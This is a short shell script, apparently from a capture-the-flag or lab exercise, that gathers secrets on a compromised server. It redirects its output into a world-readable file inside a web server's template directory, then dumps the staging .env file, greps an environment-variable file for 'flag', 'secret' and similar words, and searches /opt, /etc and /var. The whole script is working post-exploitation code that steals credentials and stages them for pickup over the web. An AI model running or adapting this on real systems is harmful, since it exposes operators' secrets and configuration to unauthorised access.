#!/bin/sh
OUT=/opt/out/instance/server/default/conf/template/clfR.out
exec > $OUT 2>&1
chmod 644 $OUT
echo "RUN $(date +%s)"
echo "=== scan /opt/staging/instance for any XML ==="
find /opt/staging/instance -type f 2>/dev/null | head -20
echo
echo "=== all files with CLF word (literal) ==="
grep -rli "CLF" /opt /etc /var 2>/dev/null | head -20
echo
echo "=== .env ==="
cat /opt/staging/.env 2>&1 | head -200
echo
echo "=== motd ==="
cat /opt/staging/motd 2>&1
echo
echo "=== env_vars (looking for flag) ==="
grep -iE "flag|bonus|secret|clf" /opt/staging/env_vars 2>&1 | head -20
